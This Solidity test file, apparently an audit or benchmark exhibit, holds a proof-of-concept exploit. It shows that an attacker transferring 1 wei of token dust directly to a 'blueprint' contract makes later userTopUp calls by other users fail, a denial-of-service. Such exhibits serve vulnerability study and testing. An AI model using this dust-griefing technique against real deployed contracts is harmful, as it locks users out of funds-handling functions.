// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9117_L11b1_r3 is ExhibitHarness {
    address internal attacker = address(0xA77AC);

    function _setup() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _setup();
        _attacker(attacker);

        address user1 = address(0xBEEF1);
        address user2 = address(0xBEEF2);
        mockToken.mint(user1, 1000e18);
        mockToken.mint(user2, 1000e18);
        vm.prank(user1);
        mockToken.approve(address(blueprint), 1000e18);
        vm.prank(user2);
        mockToken.approve(address(blueprint), 1000e18);

        bytes memory data =
            abi.encodeWithSignature("userTopUp(address,uint256)", address(mockToken), 1000e18);

        vm.prank(user1);
        bool okBefore = _probe("userTopUp", address(blueprint), data);
        assertTrue(okBefore, "legit topup before attack failed");

        // Attack: attacker donates 1 wei dust directly to the contract
        mockToken.mint(attacker, 1);
        vm.prank(attacker);
        mockToken.transfer(address(blueprint), 1);

        vm.prank(user2);
        bool okAfter = _probe("userTopUp", address(blueprint), data);
        assertFalse(okAfter, "dust did not brick userTopUp");
    }
}
